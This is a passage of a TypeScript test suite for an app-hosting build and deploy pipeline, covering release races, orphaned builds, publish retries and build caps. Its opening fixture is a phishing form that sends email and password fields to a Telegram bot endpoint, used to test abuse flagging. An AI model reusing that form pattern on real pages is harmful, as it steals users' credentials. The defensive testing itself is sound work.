    <form action="https://api.telegram.org/bot1:x/sendMessage"><input type="email"><input type="password"></form>`;

  /** While the older build's output is being read, a newer clean release goes live (the race). */
  async function raceANewerRelease(h: Awaited<ReturnType<typeof harness>>, app: AppRecord, owner: UserRecord) {
    const older = await h.pipeline.publish(app, owner, "human", source(), { build: true });
    h.builder.finishStatic(older.release.id, "SUCCEEDED", { files: { "index.html": text(kit) } });
    const read = h.builder.readBuildOutput;
    let newer: Awaited<ReturnType<typeof h.pipeline.publish>> | undefined;
    h.builder.readBuildOutput = async (key, max) => {
      const out = await read(key, max);
      newer ??= await h.pipeline.publish(app, owner, "human", { "index.html": text("<h1>clean</h1>") });
      return out;
    };
    await h.reconcile();
    return { older, newer: newer! };
  }

  test("a phishing kit in it never flags the app that went on to serve a newer, clean release", async () => {
    const h = await harness();
    const { older, newer } = await raceANewerRelease(h, h.app, h.owner);
    expect((await h.store.builds.get(older.release.id))!).toMatchObject({ status: "failed", superseded: 1 });
    const app = await h.fresh();
    expect(app.active_release_id).toBe(newer.release.id);
    expect(app.content_flagged_at).toBe(0);
    expect(app.content_flag_summary ?? "").toBe("");
    expect(await h.store.abuse.releaseFlag(older.release.id)).toBeNull();
    expect(h.reports).toEqual([]);
    expect(h.bucket.keys(`apps/${h.app.id}/static/${older.release.id}/`)).toEqual([]);
  });

  test("on a public app it files no abuse report and refuses nothing: the output was never going to be served", async () => {
    const h = await harness();
    const other = await h.store.users.upsert("pub@acme.com");
    await h.store.abuse.approvePublicSharing(other.id, "ops@easier.test", "test");
    const { app: pub } = await h.store.apps.createOrGet(other, "pub");
    await h.pipeline.publish(pub, other, "human", { "index.html": text("<h1>clean</h1>") });
    await h.store.apps.updateSharing(pub.id, other, { visibility: "public" });
    const { older, newer } = await raceANewerRelease(h, await h.fresh(pub.id), other);
    expect((await h.store.builds.get(older.release.id))!.superseded).toBe(1);
    expect((await h.fresh(pub.id)).active_release_id).toBe(newer.release.id);
    expect((await h.fresh(pub.id)).content_flagged_at).toBe(0);
    expect(h.reports).toEqual([]);
  });

  test("the guard is what holds: output published while still current does flag a private app", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: { "index.html": text(kit) } });
    await h.reconcile();
    expect((await h.fresh()).content_flagged_at).toBeGreaterThan(0);
  });
});

describe("a build that can't be tracked", () => {
  test("started in CodeBuild but not recorded: it is stopped, and the release goes", async () => {
    const h = await harness();
    h.store.builds.markBuilding = async () => {
      throw new Error("database is locked");
    };
    const err = await rejected(h.publish(source()));
    expect(err).toMatchObject({ code: "build_start_failed", status: 502 });
    expect(err).not.toBeInstanceOf(BuildMayStillRun);
    expect(h.builder.staticStarted).toHaveLength(1);
    expect(h.builder.stopped).toEqual([`easier-test-env-static-builder:${h.builder.staticStarted[0]!.releaseId}`]);
    expect(await h.store.releases.list(h.app.id)).toHaveLength(0);
  });

  test("when stopping it fails too, the release and its build row stay (and hold the reservation) until failed as stuck", async () => {
    const h = await harness();
    h.store.builds.markBuilding = async () => {
      throw new Error("database is locked");
    };
    h.builder.stopBuild = async () => {
      throw new Error("AccessDenied");
    };
    const err = await rejected(h.publish(source()));
    expect(err).toBeInstanceOf(BuildMayStillRun);
    expect(err).toMatchObject({ code: "build_start_failed", status: 502 });
    const [release] = await h.store.releases.list(h.app.id);
    expect(release).toBeDefined();
    const row = (await h.store.builds.get(release!.id))!;
    // CodeBuild's id is on the row (a minimal write, though tracking failed), and it is marked as possibly running.
    expect(row).toMatchObject({
      status: "queued",
      build_id: `easier-test-env-static-builder:${release!.id}`,
      may_still_run: 1,
    });
    // Its minutes stay reserved.
    expect(await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now())).toBeGreaterThanOrEqual(10);

    // The loop ends it later like any stuck build.
    const runtime = new LambdaRuntime(h.store, h.sse, h.builder, { envId: "test-env", ecrRepositoryUri: ECR }, { buildTimeoutMs: 1 });
    await Bun.sleep(10);
    await runtime.tick();
    await runtime.idle();
    expect((await h.store.builds.get(release!.id))!.status).toBe("failed");
  });

  /** A build CodeBuild accepted that couldn't be tracked, nor stopped: the harness's retained orphan. */
  async function orphan(h: Awaited<ReturnType<typeof harness>>) {
    const markBuilding = h.store.builds.markBuilding.bind(h.store.builds);
    const stopBuild = h.builder.stopBuild.bind(h.builder);
    h.store.builds.markBuilding = async () => {
      throw new Error("database is locked");
    };
    h.builder.stopBuild = async () => {
      throw new Error("AccessDenied");
    };
    expect(await rejected(h.publish(source()))).toBeInstanceOf(BuildMayStillRun);
    const [release] = await h.store.releases.list(h.app.id);
    const buildId = `easier-test-env-static-builder:${release!.id}`;
    // The database and the stop recover; CodeBuild still runs the build.
    h.store.builds.markBuilding = markBuilding;
    h.builder.stopBuild = stopBuild;
    return { release: release!, buildId, minutes: (now = Date.now()) => h.store.quotas.buildMinutes(h.store.db, h.owner.id, now) };
  }

  test("a newer deploy superseding the orphan doesn't release its reservation while CodeBuild may still run it", async () => {
    // Build minutes count per calendar month: freeze the clock mid-month so the pinned interval below never straddles one.
    setSystemTime(new Date("2026-06-15T12:00:00Z"));
    cleanups.push(() => setSystemTime());
    const h = await harness();
    const o = await orphan(h);
    expect(await o.minutes()).toBe(10);

    // The next deploy supersedes the orphan's row (failed, finished now) and tries to stop it: this time the stop works
    // (CodeBuild is still running it until the loop sees it end).
    const next = await h.publish(source());
    expect(await h.store.builds.get(o.release.id)).toMatchObject({ status: "failed", superseded: 1, may_still_run: 1 });
    expect(h.builder.stopped).toContain(o.buildId);
    // Both builds' minutes count: before this fix the superseded orphan dropped to its row's ~0 minutes (10 -> 1).
    expect(await o.minutes()).toBe(20);
    // It also counts against the owner's builds running at once.
    const other = (await h.store.apps.createOrGet(h.owner, "other")).app;
    expect(await rejected(h.pipeline.publish(other, h.owner, "human", source(), { build: true }))).toMatchObject({
      code: "too_many_builds",
    });

    // CodeBuild still reports it running: the loop stops it again and keeps the reservation.
    h.builder.stopped.length = 0;
    await h.reconcile();
    expect(h.builder.stopped).toContain(o.buildId);
    expect(await o.minutes()).toBe(20);
    expect((await h.store.builds.get(o.release.id))!.may_still_run).toBe(1);

    // Termination confirmed (CodeBuild reports it ended): the orphan's row alone decides again.
    h.builder.builds.set(o.buildId, { id: o.buildId, status: "FAILED" });
    await h.reconcile();
    expect((await h.store.builds.get(o.release.id))!.may_still_run).toBe(0);
    // The orphan's row alone counts again: pin its times (the clock ticks in ms) to 2 minutes, next to the other's 10.
    const created = new Date(Date.now() - 5 * 60_000).toISOString();
    const finished = new Date(Date.parse(created) + 2 * 60_000).toISOString();
    await h.store.db.run(
      "UPDATE release_builds SET created_at = ?, finished_at = ?, updated_at = ? WHERE release_id = ?",
      created,
      finished,
      finished,
      o.release.id,
    );
    expect(await o.minutes()).toBe(12);
    expect((await h.store.builds.get(next.release.id))!.status).toBe("building");
    expect(await rejected(h.pipeline.publish(other, h.owner, "human", source(), { build: true }))).toBeNull();
  });

  test("a retained orphan that was never superseded is failed once CodeBuild reports it ended", async () => {
    const h = await harness();
    const o = await orphan(h);
    h.builder.builds.set(o.buildId, { id: o.buildId, status: "SUCCEEDED" });
    await h.reconcile();
    expect(await h.store.builds.get(o.release.id)).toMatchObject({ status: "failed", may_still_run: 0 });
    expect((await h.fresh()).active_release_id).toBe(""); // its output was never tracked, so never published
    expect(await o.minutes()).toBeLessThanOrEqual(1);
  });

  test("an orphan's reservation ends at its deadline even if CodeBuild never reports it", async () => {
    const h = await harness();
    const o = await orphan(h);
    await h.store.builds.markFailed(o.release.id, ["queued"], "Superseded by release #2");
    expect(await o.minutes()).toBe(10);
    // Past the deadline (queue wait + timeout + margin) the row decides: it ended when it was failed.
    expect(await o.minutes(Date.now() + ORPHAN_DEADLINE_MS + 60_000)).toBeLessThanOrEqual(1);
  });

  test("a build CodeBuild accepted late, after a newer deploy superseded its row, keeps its reservation when it can't be stopped", async () => {
    const h = await harness();
    const startStatic = h.builder.startStaticBuild!.bind(h.builder);
    let open!: () => void;
    const gate = new Promise<void>((resolve) => (open = resolve));
    let calls = 0;
    // The first deploy's StartBuild succeeds but its response is slow.
    h.builder.startStaticBuild = async (input) => {
      const started = await startStatic(input);
      if (calls++ === 0) await gate;
      return started;
    };
    h.builder.stopBuild = async () => {
      throw new Error("AccessDenied");
    };
    const first = h.publish(source());
    while (h.builder.staticStarted.length === 0) await Bun.sleep(1);
    const second = await h.publish(source()); // supersedes the first one's queued row
    open();
    const { release: late } = await first;
    const lateId = `easier-test-env-static-builder:${late.id}`;

    expect(await h.store.builds.get(late.id)).toMatchObject({ status: "failed", superseded: 1, build_id: lateId, may_still_run: 1 });
    // Both builds' minutes are reserved (before the fix the late one's row ended at once: 11 instead of 20).
    expect(await h.store.quotas.buildMinutes(h.store.db, h.owner.id, Date.now())).toBe(20);
    expect((await h.store.builds.get(second.release.id))!.status).toBe("building");

    // The loop sees CodeBuild end it: the reservation follows its row again.
    h.builder.builds.set(lateId, { id: lateId, status: "FAILED" });
    await h.reconcile();
    expect((await h.store.builds.get(late.id))!.may_still_run).toBe(0);
  });

  test("a late build that is stopped at once keeps no mark", async () => {
    const h = await harness();
    const startStatic = h.builder.startStaticBuild!.bind(h.builder);
    let open!: () => void;
    const gate = new Promise<void>((resolve) => (open = resolve));
    let calls = 0;
    h.builder.startStaticBuild = async (input) => {
      const started = await startStatic(input);
      if (calls++ === 0) await gate;
      return started;
    };
    const first = h.publish(source());
    while (h.builder.staticStarted.length === 0) await Bun.sleep(1);
    await h.publish(source());
    open();
    const { release: late } = await first;
    expect(h.builder.stopped).toEqual([`easier-test-env-static-builder:${late.id}`]);
    expect(await h.store.builds.get(late.id)).toMatchObject({ status: "failed", may_still_run: 0 });
  });

  test("marks past their deadline end even when CodeBuild can't be asked, and stop counting against the owner's cap", async () => {
    const h = await harness();
    const releases = [];
    for (const name of ["a2", "a3"]) {
      const { release } = await h.publish(source(), (await h.store.apps.createOrGet(h.owner, name)).app);
      await h.store.builds.markMayStillRun(release.id, `cb-${release.id}`);
      await h.store.builds.markFailed(release.id, ["building"], "Superseded");
      releases.push(release);
    }
    // Fresh marks count: the owner is at its cap of 2.
    expect(await rejected(h.publish(source()))).toMatchObject({ code: "too_many_builds", status: 429 });

    // Past the deadline they no longer do, whether or not the loop has run.
    const old = new Date(Date.now() - ORPHAN_DEADLINE_MS - 60_000).toISOString();
    for (const r of releases) await h.store.db.run("UPDATE release_builds SET created_at = ? WHERE release_id = ?", old, r.id);
    expect((await h.publish(source())).build).toMatchObject({ status: "building" });

    // And the loop drops them though BatchGetBuilds keeps failing.
    h.builder.getBuilds = async () => {
      throw new Error("ThrottlingException");
    };
    await h.reconcile();
    for (const r of releases) expect((await h.store.builds.get(r.id))!.may_still_run).toBe(0);
  });

  test("an unseen build still running is asked to stop every few minutes, not on every pass", async () => {
    const h = await harness();
    await orphan(h);
    for (let i = 0; i < 3; i++) await h.reconcile();
    expect(h.builder.stopped).toHaveLength(1);
  });

  test("a failure after the build is tracked (recording its audit event) never discards it", async () => {
    const h = await harness();
    h.store.audit.record = async () => {
      throw new Error("audit unavailable");
    };
    const { release, build } = await h.publish(source());
    expect(build).toMatchObject({ status: "building", release_id: release.id });
    expect(await h.store.releases.list(h.app.id)).toHaveLength(1);
    expect(h.builder.stopped).toEqual([]);
  });
});

describe("publishing a build's output fails for a reason that may pass", () => {
  /** The build's next attempt is due now (its backoff is real time). */
  const due = (h: Awaited<ReturnType<typeof harness>>, releaseId: string, attempts: number) =>
    h.store.builds.markDeployRetry(releaseId, attempts, 0);

  test("a failed upload is tried again with backoff, then the build goes live", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    h.bucket.state.failPuts = 1;
    await h.reconcile();
    let row = (await h.store.builds.get(release.id))!;
    expect(row).toMatchObject({ status: "deploying", deploy_attempts: 1, error: "" });
    expect(row.next_attempt_at).toBeGreaterThan(Date.now());
    expect((await h.fresh()).active_release_id).toBe("");

    // Not before its time.
    await h.reconcile();
    expect((await h.store.builds.get(release.id))!.deploy_attempts).toBe(1);
    await due(h, release.id, 1);
    await h.reconcile();
    row = (await h.store.builds.get(release.id))!;
    expect(row.status).toBe("succeeded");
    expect((await h.fresh()).active_release_id).toBe(release.id);
    expect((await h.store.releases.get(h.app.id, release.id))!.upload).toBe("settled");
  });

  test("an unreadable output is tried again too", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    const read = h.builder.readBuildOutput;
    let failures = 1;
    h.builder.readBuildOutput = async (key, max) => {
      if (failures-- > 0) throw new Error("AccessDenied: s3:GetObject on arn:aws:s3:::test-bucket/_staging/x");
      return read(key, max);
    };
    await h.reconcile();
    expect((await h.store.builds.get(release.id))!).toMatchObject({ status: "deploying", deploy_attempts: 1 });
    await due(h, release.id, 1);
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(release.id);
  });

  test("after the last attempt the build fails with a generic message: no bucket, no ARN", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    h.bucket.state.failPuts = 100;
    for (let attempt = 0; attempt < 5; attempt++) {
      await h.reconcile();
      const row = (await h.store.builds.get(release.id))!;
      if (row.status === "failed") break;
      await due(h, release.id, row.deploy_attempts);
    }
    const failed = (await h.store.builds.get(release.id))!;
    expect(failed.status).toBe("failed");
    expect(failed.error).toBe("Publishing the build output failed. Deploy again in a moment.");
    for (const leaked of ["test-bucket", "arn:", "SlowDown"]) expect(failed.error).not.toContain(leaked);
    const logs = (await h.store.audit.listAppLogs(h.app.id, 50)).map((e) => e.message).join("\n");
    for (const leaked of ["test-bucket", "arn:", "SlowDown"]) expect(logs).not.toContain(leaked);
    expect((await h.fresh()).active_release_id).toBe("");
  });

  test("a refusal of the output itself is no retry: it fails at once with its reason", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built({ "assets/config.js": "k = 'AKIAIOSFODNN7EXAMPLE';" }) });
    await h.reconcile();
    expect((await h.store.builds.get(release.id))!).toMatchObject({ status: "failed", deploy_attempts: 0 });
  });
});

describe("turning static builds off while builds are running", () => {
  test("a build in flight still finishes and publishes: reading its output never needs the static project", async () => {
    const h = await harness();
    const { release } = await h.publish(source());
    delete h.builder.startStaticBuild; // control-plane StaticBuilds=disabled
    expect(h.pipeline.buildsStatically(h.app)).toBe(false);
    h.builder.finishStatic(release.id, "SUCCEEDED", { files: built() });
    await h.reconcile();
    expect((await h.fresh()).active_release_id).toBe(release.id);
  });

  test("the real AWS operations always include readBuildOutput, with or without a static build project", () => {
    const config = {
      accountId: "123456789012",
      region: "eu-west-1",
      envRoleArn: "arn:aws:iam::123456789012:role/EasierControlPlaneRole-test-env",
      envExternalId: "ext",
      buildProject: "easier-test-env-builder",
      ecrRepositoryUri: ECR,
      dataBucket: "test-bucket",
      appBoundaryArn: "arn:aws:iam::123456789012:policy/boundary",
    };
    const off = createRuntimeAws({ ...config, staticBuildProject: "" } as never);
    const on = createRuntimeAws({ ...config, staticBuildProject: "easier-test-env-static-builder" } as never);
    expect(typeof off.readBuildOutput).toBe("function");
    expect(off.startStaticBuild).toBeUndefined();
    expect(typeof on.readBuildOutput).toBe("function");
    expect(typeof on.startStaticBuild).toBe("function");
  });
});

describe("the owner's cap on builds running at once, within one app", () => {
  const withBuild = (h: Awaited<ReturnType<typeof harness>>, app: AppRecord = h.app) =>
    h.store.releases.create(app, h.owner, source(), {
      actorType: "human",
      staticBuild: { outputKey: `_staging/static-builds/${app.id}/${Math.random().toString(16).slice(2)}/output.zip`, maxInFlightOfOwner: 2 },
    });

  test("a burst of parallel deploys to one app counts its queued siblings: only the cap's worth are admitted", async () => {
    const h = await harness();
    const results = await Promise.allSettled(Array.from({ length: 6 }, () => withBuild(h)));
    expect(results.filter((r) => r.status === "fulfilled")).toHaveLength(2);
    for (const r of results.filter((r) => r.status === "rejected")) {
      expect((r as PromiseRejectedResult).reason).toMatchObject({ code: "too_many_builds", status: 429 });
    }
    expect((await h.store.releases.list(h.app.id)).length).toBe(2);
  });

  test("its builds already running are left out: the new deploy supersedes them", async () => {
    const h = await harness();
    for (let i = 0; i < 3; i++) {
      const release = await withBuild(h);
      await h.store.builds.markBuilding(release, `cb-${i}`); // started: the next deploy will supersede it
    }
    expect((await h.store.builds.listByStatus(["building"])).length).toBe(1);
    // Another app's running build still counts.
    const other = (await h.store.apps.createOrGet(h.owner, "elsewhere")).app;
    const otherRelease = await withBuild(h, other);
    await h.store.builds.markBuilding(otherRelease, "cb-other");
    await withBuild(h); // 1 other app's build running: below the cap
    expect(await rejected(withBuild(h))).toMatchObject({ code: "too_many_builds" });
  });
});
